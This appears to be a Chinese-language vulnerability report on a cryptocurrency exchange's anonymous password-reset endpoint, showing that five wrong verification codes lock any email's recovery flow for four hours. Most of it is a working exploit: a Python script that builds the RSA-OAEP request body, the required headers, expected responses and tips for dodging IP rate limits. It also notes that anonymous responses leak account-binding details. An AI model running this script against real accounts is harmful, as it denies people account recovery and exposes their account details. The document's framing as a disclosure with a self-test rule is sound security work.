# 交易所 /mapi 找回密码第一步：匿名验码 → 按邮箱锁定 4 小时（密码重置 DoS）

入口：`POST https://<host>/mapi/user/public/v3/user-certifications`
前端 resetPwd chunk 证实这就是**找回密码 step1（身份校验）**，成功后进入 `/user/public/v3/reset-password`。
上游产品线：easicoin.io（BetterBit 系交易所，`/mapi` Go/Java 网关，`mapi/user/public/**` 为匿名放行前缀）。

## 1. 前置条件

- 零账号、零 Cookie、零 Token，只要 443 可达。
- body 加密用的 **生产 RSA 公钥从首页/主 chunk 取**（2048bit，`MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8A...`）。导出为 DER 后可直接加载，无需逆向混淆逻辑。
- 明文 JSON：`{"type":"email","email":"<邮箱>","verify_code":"<6位>"}`
- 算法：**RSA-OAEP-SHA256**；明文超过约 190 字节时按 **114 字节**分块，逐块加密后拼接。
- 外层信封：`{"data": "<base64(密文)>"}`，`Content-Type: application/json`。
- 固定头：`platform: pcweb`、`Lang: en`、`guid: <任意 UUID>`。
  **guid 被服务端完全忽略**（换 guid 不重置计数，也就说明计数不在会话上）。

## 2. 复现脚本

```python
import base64, json, uuid, requests
from cryptography.hazmat.primitives import serialization, hashes
from cryptography.hazmat.primitives.asymmetric import padding

HOST = "https://<host>"
pub  = serialization.load_der_public_key(open("pub.der", "rb").read())

def enc(obj: dict) -> str:
    plain, out, CH = json.dumps(obj, separators=(",", ":")).encode(), b"", 114
    for i in range(0, len(plain), CH):
        out += pub.encrypt(
            plain[i:i+CH],
            padding.OAEP(mgf=padding.MGF1(hashes.SHA256()),
                         algorithm=hashes.SHA256(), label=None))
    return base64.b64encode(out).decode()

def probe(email: str, code: str):
    body = {"data": enc({"type": "email", "email": email, "verify_code": code})}
    hdr  = {"Content-Type": "application/json", "platform": "pcweb",
            "Lang": "en", "guid": str(uuid.uuid4())}   # 每次新 guid
    r = requests.post(f"{HOST}/mapi/user/public/v3/user-certifications",
                      headers=hdr, json=body, timeout=15)
    return r.status_code, r.json()
```

## 3. 五发定性（串行，每次换新 guid，间隔 >2s）

```text
POST /mapi/user/public/v3/user-certifications HTTP/1.1
Host: <host>
Content-Type: application/json
platform: pcweb
Lang: en
guid: 11111111-1111-4111-8111-111111111111

{"data":"<base64(RSA-OAEP-SHA256({...\"verify_code\":\"000000\"}))>"}
```

| 次数 | 错码 | 期望响应 | 含义 |
|---|---|---|---|
| 1 | 000000 | `200 {"code":20007009,...,"left_times":4,"message":"The verification code is incorrect. Please enter it again."}` | 接口匿名可用，计数已生效 |
| 2 | 000001 | 同上 `left_times:3` | 计数按邮箱递减 |
| 3 | 000002 | `left_times:2` | |
| 4 | 000003 | `left_times:1` | |
| 5 | 000004 | `200 {"code":20000089,"data":{...,"left_times":0},"message":"user login locked, please try again at 4 hours after"}` | **已锁定 4 小时** |

响应 data 中同时带 `is_bind_email/is_bind_mobile/is_bind_gfa/vague_email/vague_mobile/reset_token`（匿名亦可读），可用于推断账号绑定情况。

## 4. 判据（区分"真按邮箱锁"和"只是会话级限流"）

1. 锁定后用**同一邮箱 + 全新 guid** 再打 → 仍 `20000089`；用**大写变体** `VICTIM@EXAMPLE.COM` + 新 guid → 仍 `20000089` ⇒ 键是**归一化后的邮箱**，与 guid/会话无关。
2. 同一时刻换**全新邮箱**（如 `fresh@example.com`）+ 新 guid 提交 1 次 → `20007009` 且 `left_times:4` ⇒ 锁是 per-email，不是 per-IP/全局。
3. 三条同时成立，即证明匿名者能对**任意已知邮箱逐个**施加 4 小时锁定，且可周期性重新锁定，受害者正常找回密码流程被持续拒绝。

## 5. 常见失败原因

- 明文未按 114 字节分块 → 加密/服务端解密报错，拿不到业务码。
- 漏 `platform: pcweb` / `Lang: en` 头 → 网关层直接拒。
- 执行机带全局/记录代理时回包可能被中间层改写 → 出现假 200 假阴性，改 `--noproxy '*'` / `requests(trust_env=False)`。
- 只打 1~2 次就断言"没有锁定" → 阈值是 5 次，且必须**串行 + 每次新 guid**才能排除会话级计数。
- 速率过快触发 IP 级 `{"code":20000135}` Too many visits（约 7 次/30s，冷却约 90s）；这是 IP 限速，别误判为应用层锁定。

## 6. 边界（不要过度声明）

- 响应文案是账号级 `user login locked`，但**同一计数器是否也门控登录/其他业务尚未验证**，报告里不可当作"登录也被锁"的既成事实。
- 属于**可用性/逻辑缺陷**（密码重置流程拒绝服务），不产出账号接管、不产出会话。分级 medium。
- 复用纪律：只在自控测试收件箱上做 5 发定性，绝不对真实第三方邮箱批量施加锁定。